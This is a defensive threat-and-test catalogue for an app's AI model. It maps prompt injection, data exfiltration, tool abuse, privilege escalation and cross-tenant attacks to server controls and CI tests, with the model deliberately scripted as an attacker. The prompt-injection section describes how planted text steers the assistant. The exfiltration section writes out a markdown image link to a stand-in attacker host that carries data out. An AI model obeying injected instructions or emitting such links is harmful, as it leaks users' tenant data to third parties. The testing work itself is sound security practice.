# AI security test suite

ROADMAP 10.4. Every threat to the AI features (ADR-049 assistant, ADR-050 tools,
ADR-052 metric history, ADR-054 retrieval) is listed below, with:
- the control that stops it;
- the automated test that proves the control.

All of these tests run in CI. Integration tests use a real Postgres with
pgvector and a scripted model.

**The premise:** the model is untrusted. In the integration tests it is SCRIPTED
to behave like an attacker:
- it obeys injected instructions;
- it invents tools and passes scope arguments;
- it never stops calling tools.

What is proven is that the SERVER holds the line whatever the model does. We do
not rely on a well-behaved model. Real models are only checked for protocol
compatibility, in the opt-in live tests (`NEXUS_AI_LIVE=true`).

References are written as package.Class#method, relative to `com.nexus.api`.
`architecture.AiSecurityCatalogTest` fails if:
- a reference does not resolve to an existing test method;
- a test of `ai.AiSecurityIntegrationTest` is missing from this catalogue.

## T1 - Prompt injection

The threat: text the model reads, coming from the user, an issue, a comment or
a retrieved document, makes it act against the user or the tenant.

| Control | Proof |
|---|---|
| An injected instruction can only call tools the user could call, about data the user can see. Every tool checks access with the user's identity. | `ai.AssistantIntegrationTest#anInjectedInstructionCanOnlyReachWhatTheUserCouldAlreadySee` |
| The same holds for text that arrives through retrieval. | `ai.AiSecurityIntegrationTest#injectionThroughRetrievedContentReachesOnlyWhatTheUserCanSee` |
| Tenant text travels only in TOOL messages, never in the system prompt. | `ai.AssistantIntegrationTest#tenantTextTravelsOnlyInToolMessagesNeverInTheSystemPrompt` |
| Tenant text that imitates the protocol (roles, tool-call JSON, breakouts) stays one string value: it cannot add a message or a call. | `ai.AiSecurityIntegrationTest#tenantTextCannotForgeARoleOrAToolCall` |
| Tool names are matched exactly; the model's text is never normalised into a tool. | `ai.AssistantIntegrationTest#scopeArgumentsUnknownToolsAndMalformedArgumentsAreRefused` |

**Residual risk:** injection cannot be prevented, only made harmless. A model can
still be talked into a wrong or misleading ANSWER about data the user can see.
Answers are advice, never actions: there are no write tools (T4).

## T2 - Data exfiltration

The threat: tenant data leaves its intended reader. It might reach another
person, telemetry, a third party, or an error message.

| Control | Proof |
|---|---|
| Questions, tenant text, tool results and answers never reach logs, metric tags or audit metadata. | `ai.AiSecurityIntegrationTest#tenantContentNeverReachesLogsMetricsOrAudit` |
| The audit record is ids and outcomes only. | `ai.AssistantIntegrationTest#anAnswerIsAuditedWithoutTheQuestionOrTheAnswer` |
| A provider's error body, which may echo the prompt, never reaches an exception or a response. | `ai.infrastructure.ollama.OllamaChatModelTest#anErrorStatusNeverCarriesTheProvidersBody`, `ai.infrastructure.ollama.OllamaChatModelTest#garbageIsUnreadableWithoutEchoingIt`, `ai.infrastructure.ollama.OllamaEmbeddingModelTest#badRepliesAreUnreadableAndNeverEchoTheBody`, `ai.AssistantIntegrationTest#aProviderFailureIs503WithAFixedMessageAndIsAudited` |
| Argument errors never echo the model's input. | `ai.domain.model.ToolArgumentsTest#errorMessagesNeverEchoTheModelsInput` |
| Only the local provider exists. Anything else fails startup, and retrieval refuses to run without it. | `ai.infrastructure.config.AiConfigTest#anUnknownProviderFailsStartup`, `ai.infrastructure.config.AiConfigTest#retrievalNeedsTheLocalProviderAndIsMetered` |
| The provider URL is fixed by configuration, never by a request (SSRF). | `ai.infrastructure.ollama.OllamaChatModelTest#theBaseUrlPathIsIgnoredTheEndpointIsFixed` |
| The model has no network or database access. Its only actions are the closed tool set. | `ai.domain.model.AssistantToolTest#theToolSetIsExactlyTheRoadmapsReadOnlyList` |

**Residual risk, and a requirement for Phase 11:** an answer could contain a
markdown image or link whose URL carries data, e.g.
`![](https://evil.example/?d=...)`. The API returns answers as plain JSON
strings and never renders them (ADR-016). Clients:
- MUST render assistant answers as plain text;
- MUST NOT fetch remote resources named in them.

## T3 - Tool abuse

The threat: the model, steered or simply looping, uses the tools to:
- exhaust resources;
- reach outside its scope;
- feed hostile input to the server.

| Control | Proof |
|---|---|
| Arguments are validated like a request body: types, sizes, allowed names. Unknown arguments, including scope ids, are refused. | `ai.domain.model.ToolArgumentsTest#unknownArgumentsAreRefused`, `ai.domain.model.ToolArgumentsTest#stringsAreStrippedBoundedAndTyped`, `ai.domain.model.ToolArgumentsTest#integersAreTypedAndBounded`, `ai.AiSecurityIntegrationTest#retrievalArgumentsAreValidatedLikeARequestBody` |
| No tool takes an organization, project or user id: the scope is fixed by the server. | `ai.domain.model.AssistantToolTest#noToolTakesAScopeArgument`, `ai.application.service.AssistantToolExecutorTest#theCallerAndProjectComeFromTheScopeOnly` |
| A tool is only usable if it is offered. | `ai.application.service.AssistantToolExecutorTest#retrievalIsNeitherOfferedNorRunWhenItIsOff` |
| Hard caps per question: tool calls, model rounds, and result size per tool. | `ai.AssistantIntegrationTest#aModelThatNeverStopsCallingToolsIsCutOffAndMustAnswer`, `ai.application.service.AssistantToolExecutorTest#aResultOverTheCapIsNotSent` |
| Per-user budget and per-instance concurrency limit; a refusal costs no model time. | `ai.AssistantIntegrationTest#theAssistantHasItsOwnPerUserBudget`, `ai.application.service.AssistantServiceTest#allSlotsTakenIsBusyAndASlotIsFreedAfterwards`, `ai.application.service.AssistantServiceTest#disabledIsRefusedBeforeSpendingTheBudget` |
| Every provider call is bounded: one deadline for the whole exchange, plus a byte cap. | `ai.infrastructure.ollama.OllamaChatModelTest#aBodyTrickledAfterTheHeadersStillHitsTheDeadline`, `ai.infrastructure.ollama.OllamaChatModelTest#anEndlessBodyStopsAtTheCap`, `ai.infrastructure.ollama.OllamaEmbeddingModelTest#errorStatusTooLargeAndSlowRepliesAreUnavailable` |
| Model-supplied text never becomes a query language: metric names are validated before PromQL is built by the server. Search text is a bound parameter. | `incident.infrastructure.history.MimirMetricHistoryTest#anUnvalidatedNameNeverReachesPromQl`, `issue.IssueTextSearchIntegrationTest#hostileQueryTextIsJustText` |
| No transaction is held while the model works, so a slow model cannot pin database connections. | `ai.application.service.AssistantServiceTest#refusesToRunInsideATransaction`, `ai.AssistantIntegrationTest#anIdempotencyKeyIsIgnoredSoNoTransactionWrapsTheModel` |

## T4 - Privilege escalation

The threat: through the assistant, a user does more than their role allows. That
means reading what needs a permission they lack, or writing anything at all.

| Control | Proof |
|---|---|
| Tools are read-only. A hostile session calling every tool with hostile arguments, plus invented write tools, changes no business row. | `ai.AiSecurityIntegrationTest#aHostileSessionChangesNothingButItsOwnAuditRecord` |
| Permission-gated data stays gated (`audit.read`). | `ai.AssistantIntegrationTest#auditEventsNeedAuditRead`, `ai.application.service.AssistantToolExecutorTest#aRefusedAuditReadIsForbiddenOthersAreNotFound` |
| Access is checked on EVERY tool call, not once per question. Losing access mid-question cuts the next call. | `ai.AiSecurityIntegrationTest#accessRemovedDuringAQuestionStopsTheNextToolCall` |
| Access is checked before anything else: no budget is spent and no model runs for a refused caller. | `ai.application.service.AssistantServiceTest#accessIsCheckedBeforeAnythingElse` |

## T5 - Cross-tenant access

The threat: a user reads, or learns the existence of, another organization's
data through the assistant, retrieval or metric history.

| Control | Proof |
|---|---|
| Another organization's project gives the same 404 as a nonexistent one, byte for byte, and the model never runs. | `ai.AssistantIntegrationTest#anotherOrganizationsUserGetsTheNonexistentProject404AndTheModelNeverRuns` |
| Another tenant's issue key under my own scope is "not found", identical to a nonexistent key. | `ai.AssistantIntegrationTest#anotherTenantsIssueKeyUnderMyOwnScopeIsNotFound`, `ai.application.service.AssistantToolExecutorTest#anotherProjectsKeyNeverReachesTheQuery` |
| A private project of my own organization is invisible, both directly and through tools. | `ai.AssistantIntegrationTest#aPrivateProjectOfMyOwnOrganizationIsInvisibleBothWays` |
| Trashed issues are invisible, including while their vector is still indexed. | `ai.AssistantIntegrationTest#aTrashedIssueIsNotFound`, `ai.RetrievalIntegrationTest#aTrashedIssueIsNeverReturnedEvenWhileItsVectorIsStillThere` |
| Retrieval layer 1: the SQL compares only the scope's organization and project, even for an identical vector in another tenant. | `ai.RetrievalIntegrationTest#theIndexComparesOnlyTheScopesTenantEvenForAnIdenticalVector` |
| Retrieval layer 2: every hit is re-read with the caller's access; another tenant's id is dropped. | `ai.RetrievalIntegrationTest#theReCheckDropsAnotherTenantsIssueEvenIfTheIndexReturnedIt` |
| The index's tenant comes from the database, never from an event payload. | `ai.application.service.IssueIndexConsumerTest#aNewIssueIsQueuedWithTheTenantOfItsProjectNotOfTheEvent` |
| An outsider cannot make the server do any model work on a project they cannot see. | `ai.RetrievalIntegrationTest#anOutsiderCannotUseRetrievalOnAProjectTheyCannotSee` |
| Metric history: one Mimir tenant per organization, every query filtered by the scope's project. | `incident.infrastructure.history.MimirMetricHistoryTest#recordsAnOtlpGaugeUnderTheOrganizationsTenant`, `incident.infrastructure.history.MimirMetricHistoryTest#theQueryIsBuiltByTheServerFromTheScope`, `incident.MetricHistoryIntegrationTest#samplesComeBackAsValuesOnlyInTheirTenantAndProject`, `incident.MetricHistoryIntegrationTest#anotherOrganizationsUserReadsNothingThroughTheDigest` |

## How the suite was checked

The tests above were checked by manual mutation testing: the control was removed
or weakened, and a test had to fail.
- **Retrieval:** 9 of 9 mutants killed (ADR-054).
- **This suite:** 5 of 5 killed:
  - the question logged;
  - access not re-checked per call;
  - tool results sent as USER messages;
  - unbounded retrieval text;
  - a read tool that writes.

**The write mutant found a gap in the test first.** The hostile session only
sent INVALID keys, so the read path that wrote was never reached, and the
read-only test passed with the mutant in place. The session now also makes valid
calls and asserts they succeeded.

**Two layers stop a write from a read tool:**
- the read models run in `readOnly` transactions, so PostgreSQL refuses the
  statement ("cannot execute UPDATE in a read-only transaction") and the
  question fails with a 500, never a silent change;
- the snapshot proves no business row changed. It checks itself: one real
  write must change the fingerprint.

`architecture.AiSecurityCatalogTest` was checked the same way. A renamed
reference failed it, and a suite test removed from this file failed it.

## Adding an AI feature

1. Add the threat rows it touches here, with the test that proves each control.
2. Add new attacks to `ai.AiSecurityIntegrationTest`; the catalogue test makes
   you list them here.
3. Keep the scripted model hostile: test what the server does when the model
   misbehaves, never that a model behaves.
